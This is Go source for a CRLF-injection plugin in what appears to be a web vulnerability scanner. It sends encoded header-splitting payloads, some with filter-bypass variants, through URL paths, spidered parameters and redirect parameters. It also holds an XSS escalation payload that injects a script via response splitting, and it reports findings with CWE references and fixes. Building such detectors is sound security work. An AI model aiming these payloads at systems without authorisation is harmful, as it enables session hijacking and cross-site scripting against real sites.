package plugins

import (
	"DORM/models"
	"fmt"
	"net/http"
	"net/url"
	"strings"
)

// ==================================================
// CRLF INJECTION — v2.0 "Header Hijack"
// Encoding variants · XSS escalation
// Response splitting proof · Spider integration
// ==================================================
type CRLFPlugin struct{}

func (p *CRLFPlugin) Name() string { return "CRLF Injection (Header Hijack v2)" }

const (
	crlfCookie = "DORM_CRLF_PWN"
	crlfHeader = "X-DORM-Injected"
	crlfXSS    = "X-DORM-XSS"
	crlfScript = "<script>alert('DORM_XSS_CRLF')</script>"
)

// crlfVariant is one way to write a line break in a URL. It goes into the
// URL as it is: escaping it again would send "%250d%250a", which the server
// decodes to the text "%0d%0a" and not to a line break.
type crlfVariant struct {
	Encoded string
	Name    string
	Query   bool // not a valid escape, so only possible in a query string
}

var crlfVariants = []crlfVariant{
	{"%0d%0a", "Standard (%0d%0a)", false},
	{"%0a", "Line feed only (%0a)", false},
	{"%E5%98%8D%E5%98%8A", "Unicode Multi-Byte Bypass", false},
	{"%23%0d%0a", "Hash Prefix Bypass", false},
	{"%u000d%u000a", "IIS Unicode Bypass", true},
	{"%%0d%%0a", "Double Percent Bypass", true},
}

func (p *CRLFPlugin) Run(rc *models.RunContext, target models.ScanTarget) *models.Vulnerability {
	if !isWebPort(target.Port) {
		return nil
	}

	// A redirect is the classic place for this bug, and following it would
	// lose the injected header (and visit the site in the payload).
	client := rc.NoRedirectClient()
	baseURL := getURL(target, "")

	// inParam sets param to value, a line break and a cookie of our own.
	inParam := func(u *url.URL, param, value string, v crlfVariant) string {
		q := u.Query()
		q.Del(param)
		c := *u
		c.RawQuery = q.Encode()
		if c.RawQuery != "" {
			c.RawQuery += "&"
		}
		c.RawQuery += url.QueryEscape(param) + "=" + url.QueryEscape(value) + v.Encoded + "Set-Cookie:%20" + crlfCookie + "%3D1"
		return c.String()
	}

	// ── PHASE 1: Spider Endpoints ─────────────────────────────────────────
	// Every parameter: any of them can end up in a header (a language in a
	// cookie, a file name in Content-Disposition), not only redirect targets.
	if existing, ok := models.SharedData.Load("endpoints_" + target.IP); ok {
		for _, ep := range existing.([]models.Endpoint) {
			if ep.Method != "GET" {
				continue
			}
			u, err := url.Parse(ep.URL)
			if err != nil {
				continue
			}
			for _, param := range ep.Params {
				value := u.Query().Get(param)
				if value == "" {
					value = "1"
				}
				for _, variant := range crlfVariants[:2] {
					attack := inParam(u, param, value, variant)
					resp, err := client.Get(attack)
					if err != nil {
						continue
					}
					_ = resp.Body.Close()
					if crlfCookieSet(resp) {
						return &models.Vulnerability{
							Target:   target,
							Name:     "CRLF Injection (Spider-Discovered Endpoint)",
							Severity: "MEDIUM",
							CVSS:     6.5,
							Description: fmt.Sprintf(
								"A line break in a parameter added a header to the response.\nURL: %s\nParam: %s  Encoding: %s\nProof: the response set the cookie '%s'.",
								attack, param, variant.Name, crlfCookie,
							),
							Solution:  "Filter \\r\\n characters in all parameters.",
							Reference: "CWE-113: HTTP Response Splitting",
						}
					}
				}
			}
		}
	}

	// ── PHASE 2: URL Path Injection ───────────────────────────────────────
	for _, variant := range crlfVariants {
		if variant.Query {
			continue
		}
		crlf := variant.Encoded
		payload := fmt.Sprintf("/%sSet-Cookie:%%20%s=1%s%s:%%20dorm_injected", crlf, crlfCookie, crlf, crlfHeader)
		if resp, err := client.Get(baseURL + payload); err == nil {
			_ = resp.Body.Close()
			if crlfCookieSet(resp) || resp.Header.Get(crlfHeader) != "" {
				return &models.Vulnerability{
					Target:   target,
					Name:     "CRLF Injection (Response Splitting)",
					Severity: "MEDIUM",
					CVSS:     6.5,
					Description: fmt.Sprintf(
						"HTTP response splitting was confirmed via CRLF injection in the path.\nEncoding: %s\nPayload: %s\nProof: the response carried a header from the payload.",
						variant.Name, payload,
					),
					Solution:  "Encode or filter \\r\\n characters in user inputs.",
					Reference: "CWE-113: HTTP Response Splitting",
				}
			}
		}

		// The XSS payload also injects a header of its own: Content-Type
		// text/html on a 200 is what every HTML page answers, so the proof is
		// that this header exists and the script reached the body unencoded.
		payload = fmt.Sprintf("/%s%s:%%201%sContent-Type:%%20text/html%s%s%s", crlf, crlfXSS, crlf, crlf, crlf, url.PathEscape(crlfScript))
		if resp, err := client.Get(baseURL + payload); err == nil {
			body := models.ReadBody(resp, 65536)
			if resp.Header.Get(crlfXSS) != "" && strings.Contains(resp.Header.Get("Content-Type"), "text/html") && strings.Contains(body, crlfScript) {
				return &models.Vulnerability{
					Target:   target,
					Name:     "CRLF Injection (XSS Escalation via Response Splitting)",
					Severity: "HIGH",
					CVSS:     7.5,
					Description: fmt.Sprintf(
						"Injected headers (%s, Content-Type: text/html) and an unencoded script in the body — XSS escalation via CRLF injection confirmed.\nEncoding: %s\nPayload: %s",
						crlfXSS, variant.Name, payload,
					),
					Solution:  "Filter \\r\\n characters in all HTTP header values. Implement Content Security Policy (CSP).",
					Reference: "CWE-113 / CWE-79: XSS via CRLF Injection",
				}
			}
		}
	}

	// ── PHASE 3: Redirect Parameters on the start page ────────────────────
	root, err := url.Parse(baseURL + "/")
	if err != nil {
		return nil
	}
	for _, param := range []string{"redirect", "url", "next", "return", "dest", "target", "redir", "goto", "r", "u"} {
		for _, variant := range crlfVariants {
			attack := inParam(root, param, "http://example.com", variant)
			resp, err := client.Get(attack)
			if err != nil {
				continue
			}
			_ = resp.Body.Close()
			if crlfCookieSet(resp) {
				return &models.Vulnerability{
					Target:   target,
					Name:     fmt.Sprintf("CRLF Injection (Response Splitting — %s)", variant.Name),
					Severity: "MEDIUM",
					CVSS:     6.5,
					Description: fmt.Sprintf(
						"CRLF injection was confirmed via redirect parameter.\nParam: %s  Encoding: %s\nURL: %s\nProof: the response set the cookie '%s'.",
						param, variant.Name, attack, crlfCookie,
					),
					Solution:  "Validate redirect URLs against a whitelist and encode \\r\\n characters.",
					Reference: "CWE-113: HTTP Response Splitting",
				}
			}
		}
	}
	return nil
}

// crlfCookieSet reports whether the response sets our cookie. A page that
// writes the whole payload into a cookie of its own does not count: there the
// name is part of another cookie's value.
func crlfCookieSet(resp *http.Response) bool {
	for _, c := range resp.Cookies() {
		if c.Name == crlfCookie {
			return true
		}
	}
	return false
}
